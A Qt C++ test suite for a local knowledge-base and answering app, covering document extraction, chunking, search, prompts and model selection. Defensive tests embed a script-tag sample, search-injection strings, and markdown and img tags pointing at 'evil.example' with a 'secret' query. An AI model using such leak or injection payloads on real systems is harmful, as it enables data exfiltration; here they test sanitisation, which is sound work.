#include "AnswerStats.h"
#include "AnswerText.h"
#include "AskPrompt.h"
#include "KnowledgeBase.h"
#include "ModelCatalog.h"
#include "Temperatures.h"
#include "TextChunker.h"
#include "TextExtractor.h"

#include <QPainter>
#include <QPdfWriter>
#include <QRegularExpression>
#include <QTemporaryDir>
#include <QThread>
#include <QtTest>

#include <private/qzipwriter_p.h>

// Bytes of a gigabyte as memory is sold
static const qint64 GIB = 1024LL * 1024 * 1024;

// Tests of everything between a document and the prompt
class TestKnowledge : public QObject
{
    Q_OBJECT

private:
    // Folder for files of the tests
    QTemporaryDir m_folder;

    /*
     * Writes a file.
     *
     * Parameters:
     * - name: Name.
     * - data: Content.
     *
     * Returns: Path.
     */
    QString write(const QString &name, const QByteArray &data)
    {
        const QString path = m_folder.filePath(name);
        QFile file(path);

        if (file.open(QIODevice::WriteOnly))
        {
            file.write(data);
        }

        return path;
    }

    /*
     * Writes a zipped document.
     *
     * Parameters:
     * - name: Name.
     * - entry: Name of the main text.
     * - xml: Main text.
     *
     * Returns: Path.
     */
    QString writeZip(const QString &name, const QString &entry, const QByteArray &xml)
    {
        const QString path = m_folder.filePath(name);
        QZipWriter zip(path);
        zip.addFile(entry, xml);
        zip.close();

        return path;
    }

    /*
     * Trains everything that waits, like Trainer does.
     *
     * Parameters:
     * - base: Knowledge.
     */
    static void train(KnowledgeBase &base)
    {
        for (KnowledgeItem item = base.nextWaiting(); item.id != 0; item = base.nextWaiting())
        {
            QString error;
            QList<TextPart> parts { { QString(), item.body } };

            if (item.kind == KnowledgeItem::File)
            {
                const QFileInfo file(item.path);
                item.size = file.size();
                item.modified = file.lastModified().toMSecsSinceEpoch();
                parts = TextExtractor::read(item.path, error);
            }

            QVERIFY(error.isEmpty() ? base.finish(item, TextChunker::split(parts)) : base.fail(item, error));
        }
    }

private slots:
    /* Pieces are small, overlap, keep their place and lose nothing. */
    void cutsText()
    {
        QString text;

        for (int i = 0; i < 900; ++i)
        {
            text += QStringLiteral("word%1%2").arg(i).arg(i % 12 == 11 ? QStringLiteral(". ") : QStringLiteral(" "));
        }

        const QList<TextPart> pieces = TextChunker::split({ { QStringLiteral("page 1"), text }, { QStringLiteral("page 2"), QStringLiteral(" \n ") },
                                                            { QStringLiteral("page 3"), QStringLiteral("Short.") } });
        QVERIFY(pieces.size() > 4);
        QCOMPARE(pieces.constLast().place, QStringLiteral("page 3"));
        QCOMPARE(pieces.constLast().text, QStringLiteral("Short."));
        QString all;

        for (const TextPart &piece : pieces)
        {
            QVERIFY(piece.text.size() <= TextChunker::PIECE_SIZE);
            all += piece.text + QLatin1Char(' ');
        }

        for (int i = 0; i < 900; ++i)
        {
            QVERIFY2(all.contains(QRegularExpression(QStringLiteral("\\bword%1\\b").arg(i))), qPrintable(QString::number(i)));
        }

        QVERIFY(TextChunker::split({}).isEmpty());
    }

    /* Text without any blank, and characters of two units, come to an end. */
    void cutsTextWithoutBlanks()
    {
        QCOMPARE(TextChunker::split({ { QString(), QString(1200, QLatin1Char('x')) } }).size(), 1);
        const QList<TextPart> pieces = TextChunker::split({ { QString(), QStringLiteral("x") + QStringLiteral("\U0001F600").repeated(3000) } });
        qsizetype length = 0;

        for (const TextPart &piece : pieces)
        {
            QVERIFY(piece.text.isValidUtf16());
            length += piece.text.size();
        }

        QCOMPARE(length, 6001);
    }

    /* Encodings of text files. */
    void decodesText()
    {
        QCOMPARE(TextExtractor::decode("\xC5\xA1kola"), QStringLiteral("škola"));
        QCOMPARE(TextExtractor::decode("\xEF\xBB\xBF\xC4\x8D"), QStringLiteral("č"));
        QCOMPARE(TextExtractor::decode(QByteArray("\xFF\xFE\x0D\x01", 4)), QStringLiteral("č"));
        // Not UTF-8: something readable comes out
        QVERIFY(TextExtractor::decode("caf\xE9 au lait").startsWith(QStringLiteral("caf")));
    }

    /* HTML loses scripts and pictures. */
    void readsHtml()
    {
        const QString text = TextExtractor::fromHtml(QStringLiteral(
            "<html><head><title>T</title><style>p{color:red}</style></head><body><!-- secret --><script>alert(1)</script>"
            "<p>First &amp; second</p><img src=\"file://server/x.png\"><p>Third</p></body></html>"));
        QCOMPARE(text.trimmed().split(QLatin1Char('\n')), QStringList({ QStringLiteral("First & second"), QStringLiteral("Third") }));
    }

    /* Word and OpenDocument. */
    void readsOfficeFiles()
    {
        QString error;
        const QString word = writeZip(QStringLiteral("a.docx"), QStringLiteral("word/document.xml"),
            "<w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"><w:body><w:p><w:r><w:t>Hello </w:t></w:r>"
            "<w:r><w:t>world</w:t></w:r></w:p>\n<w:p><w:r><w:delText>gone</w:delText><w:t>Two</w:t><w:br/><w:t>lines</w:t></w:r></w:p></w:body></w:document>");
        QCOMPARE(TextExtractor::read(word, error).value(0).text, QStringLiteral("Hello world\nTwo\nlines\n"));
        const QString open = writeZip(QStringLiteral("a.odt"), QStringLiteral("content.xml"),
            "<office:document-content xmlns:office=\"o\" xmlns:text=\"t\"><office:body>\n<text:h>Title</text:h><text:p>One<text:s/><text:span>two</text:span></text:p>"
            "</office:body></office:document-content>");
        QCOMPARE(TextExtractor::read(open, error).value(0).text, QStringLiteral("Title\nOne two\n"));
        QVERIFY(error.isEmpty());
        QVERIFY(TextExtractor::read(write(QStringLiteral("broken.docx"), "no zip"), error).isEmpty());
        QVERIFY(!error.isEmpty());
        QVERIFY(TextExtractor::read(writeZip(QStringLiteral("cut.docx"), QStringLiteral("word/document.xml"), "<w:document xmlns:w=\"w\"><w:p>"), error).isEmpty());
        QVERIFY(!error.isEmpty());
    }

    /* PDF pages, also in another thread, as in the application. */
    void readsPdf()
    {
        const QString path = m_folder.filePath(QStringLiteral("a.pdf"));
        {
            QPdfWriter writer(path);
            QPainter painter(&writer);
            painter.drawText(1000, 1000, QStringLiteral("Boiler pressure"));
            writer.newPage();
            painter.drawText(1000, 1000, QStringLiteral("Second sheet"));
        }
        QString error;
        QList<TextPart> pages;
        QThread *thread_ptr = QThread::create([&]()
        {
            pages = TextExtractor::read(path, error);
        });
        thread_ptr->start();
        QVERIFY(thread_ptr->wait(20000));
        delete thread_ptr;
        QCOMPARE(error, QString());
        QCOMPARE(pages.size(), 2);
        QCOMPARE(pages[1].place, QStringLiteral("page 2"));
        QVERIFY(pages[0].text.contains(QStringLiteral("Boiler pressure")));
        QVERIFY(TextExtractor::read(write(QStringLiteral("broken.pdf"), "%PDF-1.4 nothing"), error).isEmpty());
        QVERIFY(!error.isEmpty());
    }

    /* Files without text are refused with a reason. */
    void refusesOtherFiles()
    {
        QString error;
        const QStringList paths { m_folder.filePath(QStringLiteral("missing.txt")), write(QStringLiteral("a.exe"), "MZ"),
                                  write(QStringLiteral("empty.txt"), " \n"), write(QStringLiteral("binary.txt"), QByteArray("a\0b", 3)) };

        for (const QString &path : paths)
        {
            QVERIFY2(TextExtractor::read(path, error).isEmpty(), qPrintable(path));
            QVERIFY2(!error.isEmpty(), qPrintable(path));
        }
    }

    /* Words of a question; search signs in it must do no harm. */
    void findsTerms()
    {
        QCOMPARE(KnowledgeBase::searchTerms(QStringLiteral("How do I change the Filter of the A320 filter?")),
                 QStringList({ QStringLiteral("change"), QStringLiteral("filter"), QStringLiteral("a320") }));
        QCOMPARE(KnowledgeBase::searchTerms(QStringLiteral("Kako zamenjam črpalko?")), QStringList({ QStringLiteral("zamenjam"), QStringLiteral("črpalko") }));
        QCOMPARE(KnowledgeBase::searchTerms(QStringLiteral("\"*() ' -- ;")), QStringList());
        QCOMPARE(KnowledgeBase::matchExpression({ QStringLiteral("a320"), QStringLiteral("filter"), QStringLiteral("zamenjam") }),
                 QStringLiteral("\"a320\" OR \"filte\"* OR \"zamenj\"*"));
    }

    /* Training, searching, changing and forgetting. */
    void remembers()
    {
        const QString database = m_folder.filePath(QStringLiteral("k/knowledge.db"));
        KnowledgeBase base;
        QVERIFY2(base.open(database), qPrintable(base.lastError()));
        const QString pump = write(QStringLiteral("pump.txt"), "Obtočna črpalka: najprej zapri oba ventila, nato odklopi elektriko.");
        QVERIFY(base.addFile(pump));
        QVERIFY(base.addFile(write(QStringLiteral("cake.txt"), "Bake the cake for forty minutes.")));
        QVERIFY(base.addFile(write(QStringLiteral("bad.docx"), "x")));
        QVERIFY(base.saveNote(0, QStringLiteral("Wi-Fi"), QStringLiteral("The guest network is called Shelf.")));
        // The same file twice, written in another way
        QVERIFY(base.addFile(QString(pump).replace(QStringLiteral("pump"), QStringLiteral("PUMP"))));
        QCOMPARE(base.items().size(), 4);
        train(base);
        QCOMPARE(base.nextWaiting().id, 0);

        // Another form of the word, without the accent
        QList<Passage> found = base.search(QStringLiteral("Kako zamenjam crpalko?"), 5);
        QCOMPARE(found.size(), 1);
        QCOMPARE(found[0].title, QStringLiteral("pump.txt"));
        QCOMPARE(found[0].path, QDir::cleanPath(pump));
        QCOMPARE(base.search(QStringLiteral("guest networks"), 5).value(0).title, QStringLiteral("Wi-Fi"));
        QVERIFY(base.search(QStringLiteral("\" OR NEAR( * zebra"), 5).isEmpty());
        QVERIFY(base.search(QStringLiteral("what is it?"), 5).isEmpty());

        // Only the changed file and the failed one are read again
        QCOMPARE(base.markChanged(), 1);
        train(base);
        write(QStringLiteral("cake.txt"), "Bake the bread for an hour, slowly.");
        QCOMPARE(base.markChanged(), 2);
        train(base);
        QVERIFY(base.search(QStringLiteral("forty"), 5).isEmpty());
        QCOMPARE(base.search(QStringLiteral("bread"), 5).size(), 1);

        // Knowledge of a file that disappeared stays
        QVERIFY(QFile::remove(pump));
        QCOMPARE(base.markChanged(), 2);
        train(base);
        QCOMPARE(base.search(QStringLiteral("ventil"), 5).size(), 1);

        // Another connection sees everything; forgetting removes it from the index
        KnowledgeBase other;
        QVERIFY(other.open(database));
        const qint64 id = other.search(QStringLiteral("ventil"), 5).value(0).item;
        QVERIFY(base.remove(id));
        QVERIFY(other.search(QStringLiteral("ventil"), 5).isEmpty());
        QCOMPARE(other.items().size(), 3);
    }

    /* A note that is changed while it is trained is trained again. */
    void noticesChangesWhileTraining()
    {
        KnowledgeBase base;
        QVERIFY(base.open(m_folder.filePath(QStringLiteral("race.db"))));
        QVERIFY(base.saveNote(0, QStringLiteral("N"), QStringLiteral("old")));
        const KnowledgeItem item = base.nextWaiting();
        QVERIFY(base.saveNote(item.id, QStringLiteral("N"), QStringLiteral("fresh")));
        QVERIFY(base.finish(item, { { QString(), item.body } }));
        QCOMPARE(base.nextWaiting().id, item.id);
        QVERIFY(base.search(QStringLiteral("old"), 5).isEmpty());
        train(base);
        QCOMPARE(base.search(QStringLiteral("fresh"), 5).size(), 1);
        // Deleted meanwhile
        const KnowledgeItem gone = base.item(item.id);
        QVERIFY(base.remove(item.id));
        QVERIFY(base.finish(gone, { { QString(), QStringLiteral("ghost") } }));
        QVERIFY(base.search(QStringLiteral("ghost"), 5).isEmpty());
    }

    /* Passages are numbered; short questions use the words of the one before. */
    void writesPrompts()
    {
        const QString text = AskPrompt::question(QStringLiteral("Why?"), { { 1, QStringLiteral("a.pdf"), QString(), QStringLiteral("page 2"), QStringLiteral("Because.") } });
        QVERIFY(text.contains(QStringLiteral("[1] a.pdf, page 2\nBecause.")));
        QVERIFY(text.endsWith(QStringLiteral("Question: Why?")));
        const QList<Exchange> history { { QStringLiteral("How do I service the boiler?"), QStringLiteral("...") } };
        QVERIFY(AskPrompt::searchText(QStringLiteral("And in winter?"), history).contains(QStringLiteral("boiler")));
        QCOMPARE(AskPrompt::searchText(QStringLiteral("Bake sourdough bread slowly"), history), QStringLiteral("Bake sourdough bread slowly"));
    }

    /* Nothing in an answer can reach a server. */
    void cleansAnswers()
    {
        const QString html = AnswerText::toHtml(QStringLiteral(
            "**Bold** ![x](https://evil.example/?q=secret) <img src=\"https://evil.example/2\"> [link](https://evil.example/3)\n\n1. One\n2. `a < b`"));
        QVERIFY(!html.contains(QStringLiteral("<img"), Qt::CaseInsensitive));
        QVERIFY(!html.contains(QStringLiteral("<a "), Qt::CaseInsensitive));
        QVERIFY(html.contains(QStringLiteral("Bold")));
        QVERIFY(html.contains(QStringLiteral("<ol")));
        QVERIFY(html.contains(QStringLiteral("a &lt; b")));
    }

    /* Data of the models. */
    void knowsModels()
    {
        QSet<QString> ids;
        QSet<QString> families;

        for (const ModelInfo &model : ModelCatalog::all())
        {
            ids.insert(model.id);
            families.insert(model.family);
            QCOMPARE(model.hash.size(), 64);
            QVERIFY(model.memory > model.size);
            QVERIFY(QRegularExpression(QStringLiteral("^[\\w.-]+/[\\w.-]+/resolve/[0-9a-f]{40}/$")).match(model.address).hasMatch());
        }

        QCOMPARE(ids.size(), ModelCatalog::all().size());
        QCOMPARE(families.size(), 5);
    }

    /* Models for different computers. */
    void choosesModels_data()
    {
        QTest::addColumn<qint64>("ram");
        QTest::addColumn<qint64>("gpu");
        QTest::addColumn<QStringList>("expected");
        QTest::newRow("weak") << 4 * GIB << qint64(0) << QStringList { "qwen-0.8b", "gemma-e2b", "ministral-3b", "eurollm-1.7b", "granite-3b" };
        QTest::newRow("office") << 16 * GIB << 128 * 1024 * 1024LL << QStringList { "qwen-4b", "gemma-e4b", "ministral-3b", "eurollm-1.7b", "granite-3b" };
        QTest::newRow("laptop") << 16 * GIB << 8 * GIB << QStringList { "qwen-9b", "gemma-e4b", "ministral-8b", "eurollm-9b", "granite-8b" };
        // A small model on the card is better than a large one on the processor
        QTest::newRow("small card") << 64 * GIB << 4 * GIB << QStringList { "qwen-2b", "gemma-e4b", "ministral-3b", "eurollm-1.7b", "granite-3b" };
        // Also a computer with a graphics card and the setting "CPU only"
        QTest::newRow("processor only") << 64 * GIB << qint64(0) << QStringList { "qwen-4b", "gemma-e4b", "ministral-3b", "eurollm-1.7b", "granite-3b" };
        QTest::newRow("workstation") << 64 * GIB << 24 * GIB << QStringList { "qwen-27b", "gemma-31b", "ministral-14b", "eurollm-22b", "granite-30b" };
    }

    void choosesModels()
    {
        QFETCH(qint64, ram);
        QFETCH(qint64, gpu);
        QFETCH(QStringList, expected);
        QStringList ids;

        for (const ModelInfo &model : ModelCatalog::best({ ram, gpu }))
        {
            ids.append(model.id);
        }

        QCOMPARE(ids, expected);
    }

    /* The best model of every family is offered together with the smaller ones. */
    void offersSmallerModels()
    {
        const auto ids = [](const Hardware &hardware)
        {
            QStringList result;

            for (const ModelInfo &model : ModelCatalog::offered(hardware))
            {
                result.append(model.id);
            }

            return result;
        };

        QCOMPARE(ids({ 4 * GIB, 0 }), QStringList({ "qwen-0.8b", "gemma-e2b", "ministral-3b", "eurollm-1.7b", "granite-3b" }));
        QCOMPARE(ids({ 16 * GIB, 8 * GIB }), QStringList({ "qwen-0.8b", "qwen-2b", "qwen-4b", "qwen-9b", "gemma-e2b", "gemma-e4b",
                                                         "ministral-3b", "ministral-8b", "eurollm-1.7b", "eurollm-9b",
                                                         "granite-3b", "granite-8b" }));
        QCOMPARE(ids({ 64 * GIB, 24 * GIB }).size(), ModelCatalog::all().size());
    }

    /* Tokens and time below an answer. */
    void countsTokens()
    {
        QLocale::setDefault(QLocale(QLocale::English, QLocale::UnitedStates));
        AnswerStats stats;
        stats.elapsed = 1240;
        QCOMPARE(stats.text(), QStringLiteral("Time: 1.2 s"));
        stats.count(1234, 0, 2000);
        QCOMPARE(stats.text(), QStringLiteral("Request: 1,234 tokens \u00b7 Response: 0 tokens \u00b7 Time: 1.2 s"));
        // One token has no speed yet
        stats.count(1234, 1, 5000);
        QCOMPARE(stats.speed(), 0.0);
        // The time before the first token does not count for the speed
        stats.count(1234, 2, 5100);
        stats.count(1234, 21, 7000);
        QCOMPARE(stats.speed(), 10.0);
        stats.elapsed = 72900;
        QCOMPARE(stats.text(), QStringLiteral("Request: 1,234 tokens \u00b7 Response: 21 tokens \u00b7 Time: 1 min 12 s \u00b7 10.0 tokens/s"));
    }

    /* Temperatures of different computers. */
    void choosesTemperatures()
    {
        // Laptop with graphics in the processor and a card
        Temperatures::Values values = Temperatures::choose({ { false, 86.3 }, { true, 83.7 } }, { 40 });
        QCOMPARE(values.gpu, 86);
        QCOMPARE(values.cpu, 84);
        QVERIFY(!values.cpuIsZone);
        // The graphics in the processor say nothing, so the hottest sensor is taken
        values = Temperatures::choose({ { false, 60 }, { true, 0 } }, { 27.8, 55.2 });
        QCOMPARE(values.gpu, 60);
        QCOMPARE(values.cpu, 55);
        QVERIFY(values.cpuIsZone);
        // Nothing usable
        values = Temperatures::choose({ { false, 0 } }, { -273.15, 6000 });
        QCOMPARE(values.gpu, Temperatures::UNKNOWN);
        QCOMPARE(values.cpu, Temperatures::UNKNOWN);
        QVERIFY(!values.cpuIsZone);
    }
};

QTEST_MAIN(TestKnowledge)
#include "tst_knowledge.moc"
